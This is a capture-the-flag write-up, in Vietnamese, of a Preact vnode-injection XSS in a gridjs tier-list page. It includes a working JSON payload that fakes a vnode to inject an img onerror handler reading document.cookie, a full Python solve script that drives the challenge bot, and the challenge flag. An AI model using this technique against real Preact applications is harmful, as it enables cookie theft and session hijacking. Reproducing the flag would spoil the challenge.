---
title: "Tier List"
ctf: "x3CTF 2026"
date: 2026-12-05
summary: "Preact vnode injection: JSON child có __b lọt qua guard constructor và ghi thẳng vào dangerouslySetInnerHTML → DOM XSS trên origin của bot."
tags:
  - xss
  - preact
  - bot
flag: "x3c{my_L1V3_Pr34Ct10N_T0_Th1S_:O_c952f5f1edaa}"
order: 7
---

## Summary

Challenge cho phép truyền nguyên một object JSON qua `?data=`, rồi đưa từng item vào
`gridjs.h("span", {...}, item)`. `gridjs.h` chính là `preact.createElement`, nên object
JSON trở thành `props.children`. Preact coi bất kỳ child nào có `__b > 0` là **vnode đã tồn
tại** và dựng lại nó bằng `createVNode(d.type, d.props, ...)`. Vnode mới có
`constructor: undefined` nên lọt qua guard `if (void 0 !== n.constructor) return null`
trong lúc render. Kết quả: `props.dangerouslySetInnerHTML` của attacker được áp thẳng vào
`innerHTML` → DOM XSS trên origin `http://web`, nơi bot giữ cookie `flag`.

## Challenge overview

Handout `tier-list.tar.gz` gồm 2 service:

- `web/` — nginx static, serve `index.html` + `style.css`. Trang load `gridjs@6.2.0` từ
  unpkg; gridjs bundle kèm preact 10.
- `bot/` — Alpine + Node + Puppeteer + Chromium. `socat TCP-LISTEN:55555,fork EXEC:node bot.js`.

`docker-compose.yml`:

```yaml
services:
  web:
    build: ./web
    ports: ["8000:80"]
  bot:
    build: ./bot
    ports: ["55555:55555"]
    environment:
      FLAG: x3c{...}
      WEB_URL: http://web
```

### Web

`web/src/index.html`:

```js
const data = JSON.parse(new URLSearchParams(location.search).get("data"));
// ...
const rows = data.rows.map(({ rank, items }) => [
  rank,
  items.map((item) => gridjs.h("span", { className: "tier-item" }, item))
]);
const grid = new gridjs.Grid({
  columns: [{ name: "Rank", width: "110px" }, "Items"],
  data: rows,
});
grid.render(document.getElementById("table"));
```

Không có sanitization: `items` lấy nguyên từ JSON attacker.

### Bot

`bot/src/bot.js`:

```js
await page.setCookie({
  name: "flag",
  value: FLAG,
  url: `${WEB_URL}/`,        
});
// ...
await page.goto(url);
```

`bot/src/utils.js`:

```js
function normalizeUrl(url, webUrl) {
  const web = new URL(webUrl);
  const parsed = new URL(url);
  if (parsed.hostname !== "localhost" && parsed.hostname !== "127.0.0.1") return url;
  parsed.protocol = web.protocol;   
  parsed.hostname = web.hostname;   
  parsed.port = web.port;
  return parsed.toString();         
}
```

Hai điểm quan trọng:

1. Cookie `flag` chỉ được set cho origin `WEB_URL` = `http://web`. Submit URL public
   `https://<uuid>.challs.x3c.tf:1337/...` thì bot vẫn visit, nhưng `document.cookie` rỗng.
   Phải submit URL `http://localhost/...` để `normalizeUrl` rewrite thành `http://web/...`.
2. Bot in mọi `console.log` của page ra stdout, và stdout này được socat nối thẳng vào TCP
   socket của service → đọc flag ngay trên kết nối, không cần webhook.

## Root cause: preact fake vnode qua `__b`

`gridjs.h` = preact `createElement`. Với một child duy nhất, object JSON rơi vào
`props.children`. Trong preact 10, một vnode hợp lệ được tạo bởi `createVNode` (hàm `k`
trong bundle minified) có dấu hiệu nhận biết:

```js
function k(t, n, e, r, o) {
  var i = {
    type: t, props: n, key: e, ref: r,
    __k: null, __: null, __b: 0, __e: null,
    __d: void 0, __c: null, __h: null,
    constructor: void 0,          // <-- dấu hiệu vnode
    __v: null == o ? ++p : o,
  };
  /* ... */
  return i;
}
```

Lúc render, preact từ chối mọi object không phải vnode:

```js
function M(t, n, e, /* ... */) {
  var /* ... */ E = n.type;
  if (void 0 !== n.constructor) return null;   // object thường -> bỏ qua
  // ...
}
```

Object JSON thuần có `constructor === Object`, nên nếu để nguyên sẽ không render gì.

Nhưng `diffChildren` rebuild child theo điều kiện `__b > 0`:

```js
_k[c] = null == (d = n[c]) || "boolean" == typeof d ? null
  : "string" == typeof d || "number" == typeof d || "bigint" == typeof d
      ? k(null, d, null, null, d)
  : Array.isArray(d)
      ? k(P, { children: d }, null, null, null)
  : d.__b > 0
      ? k(d.type, d.props, d.key, d.ref ? d.ref : null, d.__v)   // <-- nhánh nguy hiểm
      : d;                                                        // object thường giữ nguyên
```

Chỉ cần `__b: 1`, object attacker được đưa qua `k(...)`, tạo ra vnode mới với
`constructor: undefined`. Vnode này lọt qua guard ở `M`, được render như một `<span>` bình
thường, và `props.dangerouslySetInnerHTML.__html` được gán vào `innerHTML`:

```js
f = d.dangerouslySetInnerHTML,
f && (l && f.__html == l.__html || f.__html === t.innerHTML || (t.innerHTML = f.__html))
```

`<img src=x onerror=...>` được chèn bằng `innerHTML` nên handler chạy — CSP không có.

### Payload

```json
{
  "title": "Tier",
  "rows": [{
    "rank": "S",
    "items": [{
      "__b": 1,
      "type": "span",
      "props": {
        "dangerouslySetInnerHTML": {
          "__html": "<img src=x onerror=\"console.log('PWN:'+document.cookie)\">"
        }
      },
      "key": "k",
      "ref": null,
      "__v": 2
    }]
  }]
}
```

Lưu ý: `rows` phải là array các object `{rank, items}`, `items` là array. `__b` phải `> 0`;
`type` phải là tag hợp lệ (`"span"`); `__v` là số (dùng 2) — preact dùng để so sánh/order.

## Remote deployment: bot là TLS + hostname riêng

Instance panel hiển thị 2 service:

```
https://cca0f020-...39ead40c.challs.x3c.tf:1337          # web
ncat --ssl bf3de457-a93f-47ae-ac50-07ed4689586a.challs.x3c.tf 31337   # bot
```

Bot dùng **hostname khác** với web và bọc **TLS**. Edge envoy dùng SNI để route, nên khi
recon bằng plain TCP hoặc TLS với SNI của web host, kết nối tới `:31337` bị drop ngay
(trông như port chết / trả `400 Bad Request` cho request rác). Cách đúng là mở TLS với
`server_hostname` = hostname của bot:

```python
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
sock = ctx.wrap_socket(
    socket.create_connection((BOT_HOST, 31337), timeout=10),
    server_hostname=BOT_HOST,
)
sock.sendall(url.encode() + b"\n")
```

Sau đó đọc toàn bộ output trả về trên socket.

## Solve script

`solve.py`:

```python
import json, re, socket, ssl, urllib.parse

BOT_HOST = "bf3de457-a93f-47ae-ac50-07ed4689586a.challs.x3c.tf"
BOT_PORT = 31337

html = "<img src=x onerror=\"console.log('PWN:'+document.cookie)\">"

fake_vnode = {
    "__b": 1,
    "type": "span",
    "props": {"dangerouslySetInnerHTML": {"__html": html}},
    "key": "k",
    "ref": None,
    "__v": 2,
}
data = {"title": "Tier", "rows": [{"rank": "S", "items": [fake_vnode]}]}

url = "http://localhost/?" + urllib.parse.urlencode({"data": json.dumps(data)})

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
sock = ctx.wrap_socket(
    socket.create_connection((BOT_HOST, BOT_PORT), timeout=10),
    server_hostname=BOT_HOST,
)
sock.sendall(url.encode() + b"\n")
sock.settimeout(45)

out = b""
try:
    while True:
        chunk = sock.recv(65536)
        if not chunk:
            break
        out += chunk
except socket.timeout:
    pass

text = out.decode(errors="replace")
print(text)

m = re.search(r"x3c\{[^}]+\}", text)
print("\n FLAG:", m.group(0) if m else "not found")
```

## Flag

```
x3c{my_L1V3_Pr34Ct10N_T0_Th1S_:O_c952f5f1edaa}
```


